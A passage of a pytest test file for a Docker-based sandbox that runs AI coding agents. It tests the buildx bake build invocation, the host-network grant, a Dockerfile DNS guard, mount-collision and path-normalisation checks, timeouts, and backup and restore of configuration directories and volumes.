        Here `stderr` is load-bearing rather than empty: no process ever ran, so the
        terminal holds nothing and this is the only place the diagnosis exists.
        """
        mock_run.side_effect = FileNotFoundError("docker")
        result = compose_build()
        assert result.returncode == 127
        assert "Command not found" in result.stderr

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_unexecutable_docker_binary_keeps_exit_code_126(
        self, mock_run: MagicMock, _root: MagicMock
    ) -> None:
        mock_run.side_effect = PermissionError("docker")
        result = compose_build()
        assert result.returncode == 126
        assert "Permission denied" in result.stderr

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_bake_reads_the_compose_file_and_loads_the_image(
        self, mock_run: MagicMock, _root: MagicMock
    ) -> None:
        """The compose file stays the one build definition, named explicitly.

        Bake's own file discovery would also pick up bake files and overrides lying
        in the project root, which no other djinn call honors. `--load` is what
        compose asked for implicitly: without it a `docker-container` builder keeps
        the image in its cache and the local store never sees it.

        Naming the file does not anchor the build, though: bake resolves `context`
        against its working directory. Run elsewhere, it would build that
        directory's Dockerfile under djinn's tag.
        """
        mock_run.return_value = MagicMock(returncode=0)
        compose_build()
        argv = mock_run.call_args.args[0]
        assert argv == [
            docker_mod.DOCKER_EXECUTABLE,
            "buildx",
            "bake",
            "-f",
            "/project/docker-compose.yml",
            "-f",
            "/project/docker-compose.desktop.yml",
            "--progress",
            "plain",
            "--load",
            "dev",
            "dbus-helper",
        ]
        assert mock_run.call_args.kwargs["cwd"] == Path("/project")

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_streamed_build_still_bridges_the_host_env(
        self,
        mock_run: MagicMock,
        _root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """The env bridge must survive the change of execution helper."""
        monkeypatch.setenv("CODE_DIR", "/stale/from/shell")
        mock_run.return_value = MagicMock(returncode=0)
        compose_build(mock_app_config)
        env = mock_run.call_args.kwargs["env"]
        assert env["CODE_DIR"] == str(mock_app_config.code_dir)

    @patch("djinn_in_a_box.core.docker.is_own_container", return_value=False)
    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_only_the_build_streams(
        self,
        mock_run: MagicMock,
        _root: MagicMock,
        _own: MagicMock,
        mock_app_config: AppConfig,
    ) -> None:
        """Only the build streams, and it is not a compose call.

        Every compose subcommand has callers that read its output, so compose
        calls must stay captured even though the build next to them streams.
        """
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        compose_down(mock_app_config)
        assert mock_run.call_args.kwargs["capture_output"] is True


class TestBuildProgressOverride:
    """`plain` is the default, but it must not be a cage."""

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_override_is_honored(
        self, mock_run: MagicMock, _root: MagicMock, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setenv("DJINN_BUILD_PROGRESS", "tty")
        mock_run.return_value = MagicMock(returncode=0)
        compose_build()
        assert _progress_of(mock_run.call_args.args[0]) == "tty"

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_unusable_value_falls_back_instead_of_failing_the_build(
        self, mock_run: MagicMock, _root: MagicMock, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """A typo must not cost the whole build: buildx would reject the flag."""
        monkeypatch.setenv("DJINN_BUILD_PROGRESS", "plian")
        mock_run.return_value = MagicMock(returncode=0)
        with patch("djinn_in_a_box.core.docker.warning") as mock_warning:
            compose_build()
        assert _progress_of(mock_run.call_args.args[0]) == "plain"
        # A silent fallback would leave the user believing the override took effect.
        mock_warning.assert_called_once()
        assert "plian" in mock_warning.call_args.args[0]

    @pytest.mark.parametrize(
        ("requested", "passed"), [("rawjson", "rawjson"), ("json", "plain"), ("none", "plain")]
    )
    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_modes_are_the_ones_bake_accepts(
        self,
        mock_run: MagicMock,
        _root: MagicMock,
        monkeypatch: pytest.MonkeyPatch,
        requested: str,
        passed: str,
    ) -> None:
        """`json` was compose's renderer; bake calls it `rawjson` and rejects `json`.

        `none` appears in bake's help text, but only `buildx build` maps it to
        `quiet` — bake fails with `invalid progress mode none`.
        """
        monkeypatch.setenv("DJINN_BUILD_PROGRESS", requested)
        mock_run.return_value = MagicMock(returncode=0)
        with patch("djinn_in_a_box.core.docker.warning"):
            compose_build()
        assert _progress_of(mock_run.call_args.args[0]) == passed


def _progress_of(argv: list[str]) -> str:
    return argv[argv.index("--progress") + 1]


def _allow_grants(argv: list[str]) -> list[str]:
    return [argv[i + 1] for i, arg in enumerate(argv) if arg == "--allow"]


class TestBuildNetworkGrant:
    """A `host` build network needs buildx's consent, and gets exactly that much.

    Since buildx 0.37.2 bake rejects an ungranted `network.host` entitlement, and
    `docker compose build` has no way to grant it — which is why the build calls
    bake directly. The grant is consent to share the host's network namespace, so
    it must follow the requested network exactly: missing, the build fails before
    its first step; given on every build, it would sign away a protection nobody
    asked to lose.
    """

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_host_network_grants_network_host_only(
        self, mock_run: MagicMock, _root: MagicMock, tmp_path: Path
    ) -> None:
        mock_run.return_value = MagicMock(returncode=0)
        compose_build(AppConfig(code_dir=tmp_path, build=BuildConfig(network="host")))
        assert _allow_grants(mock_run.call_args.args[0]) == ["network.host"]

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_default_network_grants_nothing(
        self, mock_run: MagicMock, _root: MagicMock, mock_app_config: AppConfig
    ) -> None:
        mock_run.return_value = MagicMock(returncode=0)
        compose_build(mock_app_config)
        assert _allow_grants(mock_run.call_args.args[0]) == []

    @patch("djinn_in_a_box.core.docker.get_project_root", return_value=Path("/project"))
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_grant_follows_the_network_the_compose_file_receives(
        self,
        mock_run: MagicMock,
        _root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        """Request and grant come from one value, so they cannot disagree.

        A stale shell export loses to the configured network on both sides; without
        a config the exported value is what compose interpolates, so it is also
        what gets granted.
        """
        monkeypatch.setenv("DJINN_BUILD_NETWORK", "host")
        mock_run.return_value = MagicMock(returncode=0)

        compose_build(mock_app_config)
        assert mock_run.call_args.kwargs["env"]["DJINN_BUILD_NETWORK"] == "default"
        assert _allow_grants(mock_run.call_args.args[0]) == []

        compose_build(None)
        assert mock_run.call_args.kwargs["env"]["DJINN_BUILD_NETWORK"] == "host"
        assert _allow_grants(mock_run.call_args.args[0]) == ["network.host"]


class TestDockerfileDnsGuard:
    """The build must refuse a network it cannot resolve names on.

    Without this the agent installs discover the failure one timeout at a time —
    measured once at 70 minutes before npm gave up.
    """

    @staticmethod
    def _dockerfile() -> str:
        return (Path(__file__).parents[1] / "Dockerfile").read_text()

    @staticmethod
    def _run_instructions() -> list[str]:
        """The Dockerfile's RUN instructions, each with its continuations joined.

        Layer boundaries are what matter here, so line continuations must be folded
        back into one string — a guard on the next physical line is in the same
        instruction, a guard in the next RUN is not.
        """
        text = (Path(__file__).parents[1] / "Dockerfile").read_text()
        joined = text.replace("\\\n", " ")
        # Indented or lower-case RUN is still a RUN; matching the literal prefix only
        # would let a renamed-but-real layer slip past this whole check.
        return [line for line in joined.splitlines() if re.match(r"^\s*RUN\s+", line, re.I)]

    def test_guard_shares_the_run_of_every_layer_it_protects(self) -> None:
        """The guard must sit *inside* the download's instruction, not before it.

        A guard in its own layer can stay cached while the download below re-runs —
        only sharing a RUN shares the cache decision. `npm install -g` is the layer
        that matters most: an agent ARG bump re-runs it (like every RUN after the ARG
        block) while the layers above stay cached, and its failure mode cost 70 minutes.
        """
        instructions = self._run_instructions()
        assert instructions, "no RUN instructions parsed — has the Dockerfile moved?"
        for needle in ("apt-get update", "npm install -g"):
            owners = [i for i in instructions if needle in i]
            assert owners, f"{needle} vanished from the Dockerfile"
            for owner in owners:
                assert "check-build-dns.sh" in owner, (
                    f"the RUN containing {needle!r} does not call the DNS guard, "
                    "so it can be cached away from it"
                )

    def test_guard_runs_before_the_download_it_shares_a_layer_with(self) -> None:
        # `guard && download` fails first; `download && guard` would be decoration.
        for instruction in self._run_instructions():
            if "check-build-dns.sh" not in instruction:
                continue
            for needle in ("apt-get update", "npm install -g"):
                if needle in instruction:
                    assert instruction.index("check-build-dns.sh") < instruction.index(needle)

    def test_guard_names_the_escape_hatch_and_its_cost(self) -> None:
        # A message that does not say what to do costs another debugging session —
        # and one that hides the trade-off invites an uninformed `host`.
        script = (Path(__file__).parents[1] / "scripts" / "check-build-dns.sh").read_text()
        assert "djinn config set build.network host" in script
        assert "host's network namespace" in script


class TestComposeRun:
    """Tests for compose_run function."""

    @staticmethod
    def _without_runtime_mounts(monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", _empty_mount_args)

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_serializes_all_mounts_and_uses_the_first_target_as_workdir(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        options = ContainerOptions(
            mounts=(
                ContainerMount(Path("/host/readonly"), Path("/work/one"), read_only=True),
                ContainerMount(Path("/host/readwrite"), Path("/work/two")),
            )
        )

        compose_run(mock_app_config, options, command="echo", interactive=False)

        cmd = mock_run.call_args.args[0]
        assert cmd[cmd.index("-v") : cmd.index("-v") + 2] == [
            "-v",
            "/host/readonly:/work/one:ro",
        ]
        second_mount = cmd.index("-v", cmd.index("-v") + 1)
        assert cmd[second_mount : second_mount + 2] == ["-v", "/host/readwrite:/work/two"]
        assert cmd[cmd.index("--workdir") + 1] == "/work/one"

    @pytest.mark.parametrize("interactive", [True, False])
    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_emits_empty_zone_sources_without_using_them_as_workdir(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        interactive: bool,
    ) -> None:
        """An empty assigned source mounts without changing workdir."""
        self._without_runtime_mounts(monkeypatch)
        zones_file = mock_app_config.config_root.parent / "zones.toml"
        monkeypatch.setattr(zones_mod, "ZONES_FILE", zones_file)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        empty_source = Path(f"{mock_app_config.config_root}.shared") / "claude" / "projects"
        empty_source.mkdir(parents=True)
        sqlite_source = Path(f"{mock_app_config.config_root}.local") / "codex" / "sqlite"
        sqlite_source.mkdir(parents=True)

        overlay_args = get_zone_overlay_mount_args(mock_app_config)
        compose_run(
            mock_app_config,
            ContainerOptions(),
            command=None if interactive else "codex exec test",
            interactive=interactive,
        )

        expected = f"{empty_source}:/home/dev/.claude/projects"
        assert expected in overlay_args
        cmd = mock_run.call_args.args[0]
        assert expected in cmd
        sqlite_spec = f"{sqlite_source}:/home/dev/.codex/sqlite"
        assert overlay_args[
            overlay_args.index(sqlite_spec) - 1 : overlay_args.index(sqlite_spec) + 1
        ] == ["-v", sqlite_spec]
        assert cmd[cmd.index(sqlite_spec) - 1 : cmd.index(sqlite_spec) + 1] == [
            "-v",
            sqlite_spec,
        ]
        assert "--workdir" not in cmd

    def test_skips_zone_overlay_when_its_source_is_missing(
        self, mock_app_config: AppConfig, monkeypatch: pytest.MonkeyPatch, tmp_path: Path
    ) -> None:
        monkeypatch.setattr(zones_mod, "ZONES_FILE", tmp_path / "zones.toml")

        assert get_zone_overlay_mount_args(mock_app_config) == []

    @pytest.mark.parametrize("source_kind", ("regular", "symlink"))
    def test_rejects_non_directory_zone_source_after_assignment_resolution(
        self,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        source_kind: str,
    ) -> None:
        source = Path(f"{mock_app_config.config_root}.local") / "claude" / "jobs"
        source.parent.mkdir(parents=True)
        if source_kind == "regular":
            source.write_text("not a directory")
        else:
            outside = source.parent / "outside"
            outside.mkdir()
            source.symlink_to(outside, target_is_directory=True)
        by_agent: dict[str, dict[ZoneName, tuple[Path, ...]]] = {
            agent: {"local": (), "shared": ()} for agent in zones_mod.ZONE_CONTAINER_TARGETS
        }
        by_agent["claude"]["local"] = (Path("jobs"),)
        assignments = ZoneAssignments(by_agent, ())

        def load_assignments(_config: AppConfig | None = None) -> ZoneAssignments:
            return assignments

        monkeypatch.setattr(zones_mod, "load_zone_assignments", load_assignments)

        with pytest.raises(ZoneConfigurationError, match="not a directory"):
            get_zone_overlay_mount_args(mock_app_config)

    def test_rejects_mount_at_a_reserved_zone_overlay_target(
        self,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
    ) -> None:
        zones_file = tmp_path / "zones.toml"
        monkeypatch.setattr(zones_mod, "ZONES_FILE", zones_file)

        with pytest.raises(
            MountCollisionError, match=r"reserved mount at /home/dev/\.claude/projects"
        ):
            validate_container_mounts(
                (ContainerMount(tmp_path, Path("/home/dev/.claude/projects")),),
                mock_app_config,
                DockerMode.NONE,
                shell_args=[],
            )

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_rejects_canonical_alias_target_inside_host_bind(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        options = ContainerOptions(
            mounts=(ContainerMount(tmp_path, Path("/home/dev/.config/claude/custom")),)
        )

        with pytest.raises(MountCollisionError, match=r"inside host bind /home/dev/\.claude"):
            compose_run(mock_app_config, options, command="echo", interactive=False)
        mock_run.assert_not_called()

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_emits_normalized_direct_mount_target(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        options = ContainerOptions(
            mounts=(ContainerMount(tmp_path, Path("/home/dev/tmp/../work")),)
        )

        compose_run(mock_app_config, options, command="echo", interactive=False)

        cmd = mock_run.call_args.args[0]
        assert f"{tmp_path}:/home/dev/work" in cmd
        assert cmd[cmd.index("--workdir") + 1] == "/home/dev/work"

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_reuses_dynamic_mount_args_for_validation_and_command(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        shell_args = ["-v", "/host/.zshrc:/home/dev/.zshrc.local:ro"]
        shell = MagicMock(return_value=shell_args)
        monkeypatch.setattr(docker_mod, "get_shell_mount_args", shell)

        compose_run(mock_app_config, ContainerOptions(), command="echo", interactive=False)

        shell.assert_called_once_with(mock_app_config)
        assert shell_args[1] in mock_run.call_args.args[0]

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_emits_canonical_runtime_mount_targets(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
    ) -> None:
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        shell_args = ["-v", "/host:/home/dev/tmp/../runtime:ro"]

        compose_run(
            mock_app_config,
            ContainerOptions(),
            command="echo",
            interactive=False,
            shell_mount_args=shell_args,
        )

        cmd = mock_run.call_args.args[0]
        assert "/host:/home/dev/runtime:ro" in cmd
        assert "/host:/home/dev/tmp/../runtime:ro" not in cmd

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_omits_workdir_without_mounts(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")

        compose_run(mock_app_config, ContainerOptions(), command="echo", interactive=False)

        assert "--workdir" not in mock_run.call_args.args[0]

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_rejects_mount_collisions_before_starting_compose(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        options = ContainerOptions(
            mounts=(ContainerMount(Path("/host/source"), Path("/home/dev/.claude")),)
        )

        with pytest.raises(MountCollisionError):
            compose_run(mock_app_config, options, command="echo", interactive=False)

        mock_run.assert_not_called()

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_rejects_normalized_alias_of_compose_target_before_starting_compose(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
        monkeypatch: pytest.MonkeyPatch,
        tmp_path: Path,
    ) -> None:
        self._without_runtime_mounts(monkeypatch)
        mock_root.return_value = Path("/project")
        source = tmp_path / "source"
        source.mkdir()
        mounts = resolve_container_mounts((f"{source}:/home/dev/mount/../.claude",))

        with pytest.raises(MountCollisionError, match=r"conflict path: /home/dev/\.claude"):
            compose_run(
                mock_app_config,
                ContainerOptions(mounts=mounts),
                command="echo",
                interactive=False,
            )

        mock_run.assert_not_called()

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_run_headless_with_timeout(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
    ) -> None:
        """Test headless run passes timeout to subprocess."""
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="output", stderr="")

        options = ContainerOptions()
        result = compose_run(
            mock_app_config,
            options,
            command="echo test",
            interactive=False,
            timeout=300,
        )

        assert result.success is True
        assert result.stdout == "output"
        # Verify timeout was passed
        call_kwargs = mock_run.call_args[1]
        assert call_kwargs["timeout"] == 300

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_run_handles_timeout_expiration(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
    ) -> None:
        """Test returns exit code 124 when timeout expires."""
        import subprocess

        mock_root.return_value = Path("/project")
        mock_run.side_effect = subprocess.TimeoutExpired(cmd="test", timeout=10)

        options = ContainerOptions()
        result = compose_run(
            mock_app_config,
            options,
            command="long_running_command",
            interactive=False,
            timeout=10,
        )

        # Return code 124 is conventional for timeout (like GNU timeout)
        assert result.returncode == 124
        assert "Timeout" in result.stderr

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_run_headless_mode(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
    ) -> None:
        """Test headless mode adds -T flag and captures output."""
        mock_root.return_value = Path("/project")
        mock_run.return_value = MagicMock(returncode=0, stdout="captured", stderr="")

        options = ContainerOptions()
        result = compose_run(
            mock_app_config,
            options,
            command="echo hello",
            interactive=False,
        )

        cmd = mock_run.call_args[0][0]
        assert "-T" in cmd
        assert result.stdout == "captured"


class TestComposeRunErrorHandling:
    """Tests for subprocess error handling in compose_run."""

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_handles_docker_not_found(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
    ) -> None:
        """Test graceful handling when docker command is not found."""
        mock_root.return_value = Path("/project")
        mock_run.side_effect = FileNotFoundError("[Errno 2] No such file or directory: 'docker'")

        options = ContainerOptions()
        result = compose_run(mock_app_config, options, command="test", interactive=False)

        # Should return error result, not crash
        assert result.returncode == 127  # Command not found convention
        assert "docker" in result.stderr.lower() or "not found" in result.stderr.lower()

    @patch("djinn_in_a_box.core.docker.get_project_root")
    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_handles_permission_error(
        self,
        mock_run: MagicMock,
        mock_root: MagicMock,
        mock_app_config: AppConfig,
    ) -> None:
        """Test graceful handling when docker socket is inaccessible."""
        mock_root.return_value = Path("/project")
        mock_run.side_effect = PermissionError("Permission denied: '/var/run/docker.sock'")

        options = ContainerOptions()
        result = compose_run(mock_app_config, options, command="test", interactive=False)

        assert result.returncode == 126  # Permission denied convention
        assert "permission" in result.stderr.lower()


class TestGetExistingVolumesByCategory:
    """Tests for get_existing_volumes_by_category."""

    def test_returns_existing_volumes(self) -> None:
        def _exists(name: str) -> bool:
            return name == "djinn-uv-cache"

        cat_patch = patch.dict(
            "djinn_in_a_box.core.docker.VOLUME_CATEGORIES",
            {"cache": ["djinn-uv-cache", "djinn-tools-cache"]},
            clear=True,
        )
        with (
            cat_patch,
            patch("djinn_in_a_box.core.docker.volume_exists") as mock_exists,
        ):
            mock_exists.side_effect = _exists
            result = get_existing_volumes_by_category("cache")
            assert result == ["djinn-uv-cache"]

    def test_returns_empty_for_unknown_category(self) -> None:
        result = get_existing_volumes_by_category("nonexistent")
        assert result == []

    def test_returns_empty_when_no_volumes_exist(self) -> None:
        cat_patch = patch.dict(
            "djinn_in_a_box.core.docker.VOLUME_CATEGORIES",
            {"cache": ["djinn-uv-cache"]},
            clear=True,
        )
        with (
            cat_patch,
            patch("djinn_in_a_box.core.docker.volume_exists", return_value=False),
        ):
            result = get_existing_volumes_by_category("cache")
            assert result == []


class TestGetConfigRoot:
    """Tests for get_config_root."""

    def test_uses_env_variable(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setenv("DJINN_CONFIG_ROOT", "/custom/config")
        assert get_config_root() == Path("/custom/config")

    def test_falls_back_to_default(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.delenv("DJINN_CONFIG_ROOT", raising=False)
        assert get_config_root() == Path.home() / ".djinn" / "config"

    def test_expands_user_home(self, monkeypatch: pytest.MonkeyPatch) -> None:
        monkeypatch.setenv("DJINN_CONFIG_ROOT", "~/myconfig")
        assert get_config_root() == Path.home() / "myconfig"


class TestGetExistingSyncPathsByCategory:
    """Tests for get_existing_sync_paths_by_category."""

    def test_returns_only_existing_dirs(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setenv("DJINN_CONFIG_ROOT", str(tmp_path))
        (tmp_path / "claude").mkdir()
        # "unused-agent" dir intentionally missing

        cat_patch = patch.dict(
            "djinn_in_a_box.core.docker.SYNC_PATHS",
            {"credentials": ["claude", "unused-agent"]},
            clear=True,
        )
        with cat_patch:
            result = get_existing_sync_paths_by_category("credentials")

        assert result == [tmp_path / "claude"]

    def test_uses_config_root_from_config(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.delenv("DJINN_CONFIG_ROOT", raising=False)
        code_dir = tmp_path / "projects"
        code_dir.mkdir()
        configured_root = tmp_path / "configured-root"
        (configured_root / "claude").mkdir(parents=True)
        config_file = tmp_path / "config.toml"
        save_config(AppConfig(code_dir=code_dir, config_root=configured_root), config_file)
        config = load_config(config_file)

        cat_patch = patch.dict(
            "djinn_in_a_box.core.docker.SYNC_PATHS",
            {"credentials": ["claude"]},
            clear=True,
        )
        with cat_patch:
            result = get_existing_sync_paths_by_category("credentials", config)

        assert result == [configured_root / "claude"]

    def test_env_root_wins_over_config(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        code_dir = tmp_path / "projects"
        code_dir.mkdir()
        configured_root = tmp_path / "configured-root"
        env_root = tmp_path / "env-root"
        (configured_root / "unused-agent").mkdir(parents=True)
        (env_root / "claude").mkdir(parents=True)
        monkeypatch.setenv("DJINN_CONFIG_ROOT", str(env_root))
        config_file = tmp_path / "config.toml"
        save_config(AppConfig(code_dir=code_dir, config_root=configured_root), config_file)
        config = load_config(config_file)

        cat_patch = patch.dict(
            "djinn_in_a_box.core.docker.SYNC_PATHS",
            {"credentials": ["claude", "unused-agent"]},
            clear=True,
        )
        with cat_patch:
            result = get_existing_sync_paths_by_category("credentials", config)

        assert result == [env_root / "claude"]

    def test_returns_empty_for_unknown_category(self) -> None:
        assert get_existing_sync_paths_by_category("nonexistent") == []


class TestBackupSyncPath:
    """Tests for backup_sync_path."""

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_command_structure(self, mock_run: MagicMock, tmp_path: Path) -> None:
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        source = tmp_path / "claude"
        source.mkdir()
        dest = tmp_path / "staging"
        dest.mkdir()

        result = backup_sync_path(source, dest)

        assert result.success
        args = mock_run.call_args[0][0]
        assert args[:2] == ["tar", "czf"]
        assert str(dest / "djinn-sync-claude.tar.gz") in args
        assert str(source) in args


class TestRestoreSyncPath:
    """Tests for restore_sync_path."""

    def test_missing_archive_returns_error(self, tmp_path: Path) -> None:
        result = restore_sync_path("claude", tmp_path)
        assert not result.success
        assert not result.extraction_admitted
        assert "Archive not found" in result.stderr

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_creates_target_dir_and_extracts(
        self,
        mock_run: MagicMock,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        config_root = tmp_path / "config"
        monkeypatch.setenv("DJINN_CONFIG_ROOT", str(config_root))
        source = tmp_path / "staging"
        source.mkdir()
        archive = source / "djinn-sync-claude.tar.gz"
        archive.touch()
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")

        result = restore_sync_path("claude", source)

        assert result.success
        assert (config_root / "claude").is_dir()
        args = mock_run.call_args[0][0]
        assert args[:2] == ["tar", "xzf"]

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_uses_config_root_from_config(
        self,
        mock_run: MagicMock,
        tmp_path: Path,
        monkeypatch: pytest.MonkeyPatch,
    ) -> None:
        monkeypatch.delenv("DJINN_CONFIG_ROOT", raising=False)
        code_dir = tmp_path / "projects"
        code_dir.mkdir()
        configured_root = tmp_path / "configured-root"
        config_file = tmp_path / "config.toml"
        save_config(AppConfig(code_dir=code_dir, config_root=configured_root), config_file)
        config = load_config(config_file)
        source = tmp_path / "staging"
        source.mkdir()
        (source / "djinn-sync-claude.tar.gz").touch()
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")

        result = restore_sync_path("claude", source, config)

        assert result.success
        assert (configured_root / "claude").is_dir()


class TestClearSyncPath:
    """Tests for clear_sync_path."""

    def test_clears_contents_preserves_dir(self, tmp_path: Path) -> None:
        target = tmp_path / "claude"
        target.mkdir()
        (target / "file1.txt").write_text("content")
        (target / "subdir").mkdir()
        (target / "subdir" / "file2.txt").write_text("nested")

        assert clear_sync_path(target)
        assert target.is_dir()
        assert list(target.iterdir()) == []

    def test_returns_false_for_missing_path(self, tmp_path: Path) -> None:
        assert not clear_sync_path(tmp_path / "missing")


class TestSyncArchiveHelpers:
    """Tests for is_sync_archive and extract_sync_path_name."""

    def test_is_sync_archive_detects_prefix(self) -> None:
        assert is_sync_archive("djinn-sync-claude.tar.gz")
        assert not is_sync_archive("djinn-opencode-data.tar.gz")
        assert not is_sync_archive("random.tar.gz")

    def test_extract_sync_path_name(self) -> None:
        assert extract_sync_path_name("djinn-sync-claude.tar.gz") == "claude"
        assert extract_sync_path_name("djinn-sync-repo-dotfiles.tar.gz") == "repo-dotfiles"


class TestBackupVolume:
    """Tests for backup_volume."""

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_successful_backup(self, mock_run: MagicMock) -> None:
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        result = backup_volume("djinn-opencode-data", Path("/tmp/staging"))
        assert result.success
        assert result.returncode == 0

    @patch("djinn_in_a_box.core.docker.subprocess.run")
    def test_backup_command_structure(self, mock_run: MagicMock) -> None:
        mock_run.return_value = MagicMock(returncode=0, stdout="", stderr="")
        backup_volume("djinn-opencode-data", Path("/tmp/staging"))
        args = mock_run.call_args[0][0]
        assert args[0:3] == [docker_mod.DOCKER_EXECUTABLE, "run", "--rm"]
        assert "djinn-opencode-data:/source:ro" in args[4]
        assert "/tmp/staging:/backup" in args[6]
        assert "alpine" in args
        assert "tar" in args

    @patch("djinn_in_a_box.core.docker.subprocess.run")
